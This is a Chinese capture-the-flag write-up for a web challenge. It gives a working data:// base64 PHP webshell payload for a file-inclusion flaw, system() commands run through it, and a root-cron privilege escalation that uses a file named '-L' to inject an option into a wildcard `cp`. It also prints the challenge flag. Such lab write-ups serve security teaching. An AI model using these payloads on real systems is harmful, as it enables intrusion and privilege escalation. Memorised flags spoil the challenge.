---
title: 术之尽头
categories:
  - 2026极客
  - Web
tags:
  - 文件包含
  - data伪协议
  - 软链接
  - 定时任务
description: web 困难
abbrlink: 3b4342ce
date: 2026-12-20 18:40:00
---

<!-- more -->

## 1. 信息收集

- 观察页面四张图片，查看源码
- 后面四个是图片文件被引用了一下
- 第一个文件 `/assets/css/style.css` 是这个网页的展示格式，里面有 `.robots-page` 样式，可以看出网站做了相关 robots 的样式并且有内容，所以可能要去 robots 相关目录下面寻找下一步的线索
- CSS 里还有 `.forbidden` 样式，有自定义的禁止访问界面
- 访问 `robots.txt`，页面里是 `User-agent: *`、`Disallow: /flllaaag.php`，去尝试访问

![直接访问被拦截](01-access-blocked.png)

## 2. 控制台线索

- 查看 `robots.txt` 页面源码，发现它引用了 `/assets/robots.min.js`，把源码抓下来放到本地看
- 是用特定数字跟一个数组做异或运算并 ASCII 解码回字符，最前面的 `console.log` 把结果打印到浏览器控制台
- 打开控制台，看到新的线索 `/truueechallenge.php`，去访问这个文件

![异或解码源码](02-xor-source.png)

![robots.txt 与控制台线索](03-console-clue.png)

## 3. 文件包含

- `/truueechallenge.php` 直接访问会高亮源码，存在文件包含漏洞

![文件包含源码与 nowdoc 校验](04-nowdoc-check.png)

- php 的 nowdoc 写法 `<<<'PHP'` 开始一个 nowdoc 字符串，中间内容原样作为字符串，不解析其中变量，以 `PHP` 结束
- nowdoc 里是一句话木马 `<?php @eval($_POST['cmd']); ?>`，`trim` 去掉首尾换行后赋给 `$cmd`
- 对 `file` 参数先把空格替换为 `+`（URL 里的 `+` 会被 PHP 解析成空格），再用 `substr($file, 25)` 跳过前 25 个字符，base64 解码后跟 `$cmd` 不一致就 `die("blocked")`
- 前 25 位正好是 `data://text/plain;base64,`，所以 `include` 的整个 `file` 必须是 data 伪协议开头
- 传递的是参数，没有往文件里写的函数，`include` 也是直接包含我们的参数，所以用流封装器 `data` 伪协议，成功写入一次性木马
- payload：`file=data://text/plain;base64,PD9waHAgQGV2YWwoJF9QT1NUWydjbWQnXSk7ID8+`，POST `cmd=system('whoami');`
- 这里也要 HTTPS，火绒关了也一样
- 执行 `whoami` 发现当前是 `www-data` 最低权限，再 `ls ../` 目录穿越往上看看有些啥

![data 伪协议与 whoami](05-whoami-lowpriv.png)

## 4. 找 flag

- 一条条翻肯定不现实，先看启动配置 `start.sh` 和环境变量：`cmd=system('cat /start.sh; env; ls -la /tmp /root /home /var/www/html 2>/dev/null');`
- 回显里 `start.sh` 把 `FLAG` 写到 `/tmp/flag` 并设成 `root` 的 `700`，最终在 `/tmp` 下发现了 flag
- 直接 `cat` 因为需要 root 权限被拒绝，所以接下来需要提权

![start.sh、环境变量与目录回显](06-find-flag-in-tmp.png)

![ls -la /tmp](07-startsh-cron.png)

![ls -la /tmp 回显](08-cron-detail.png)

- `start.sh` 中藏着后台定时任务：以 root 身份每 5 秒把 `/var/www/html/primary` 里的文件 `cp -P *` 复制到公开目录 `/var/www/html/marstream`，再 `chmod 755 -R` 放开权限

![定时任务：创建目录与权限](10-cron-copy-rule.png)

![定时任务：循环复制](11-cron-copy-detail.png)

- 把 `/tmp` 跟 `/var/www/html` 的目录拉下来看：对 flag 没有读写权限，但对 `primary` 有完整读写权限（777），突破口是 `primary`

![目录权限](09-file-permission.png)

## 5. 软链接提权

- 在 `primary` 里建软链接和 `-L` 文件：`ln -sf /tmp/flag /var/www/html/primary/zzflag; touch /var/www/html/primary/-L`
- `ln -sf` 创建软链接，类似快捷方式，让它指向目标文件 `/tmp/flag`，`-f` 强制覆盖
- `/var/www/html/primary/zzflag`：在可写目录 `primary` 里生成一个叫 `zzflag` 的快捷方式
- `touch /var/www/html/primary/-L` 创建空文件，名为 `-L`，为了后续列出所有目录时这个文件名会被当成命令
- `ls -la /var/www/html/primary` 看看文件有没有建好

![创建软链接和 -L 文件](12-symlink-created.png)

- 定时任务实际执行 `cp -P * /var/www/html/marstream/`：`-P` 复制时不跟随软链接，但用了通配符 `*`，Linux 会把通配符展开成目录里的所有文件名并按字母排序，所以 `-L` 排在 `zzflag` 前面
- 展开后相当于 `cp -P -L zzflag /var/www/html/marstream/`，`-L` 代表强制跟随软链接，跟 `-P` 冲突，后面的选项覆盖前面的，软链接成立
- 等最多 5 秒定时任务触发，`/var/www/html/marstream/zzflag` 成了 `/tmp/flag` 的副本，直接读取

![拿到 flag](13-flag-via-symlink.png)

`SYC{8e2d7f7e-5e19-4076-8304-8445ed3b8a17}`
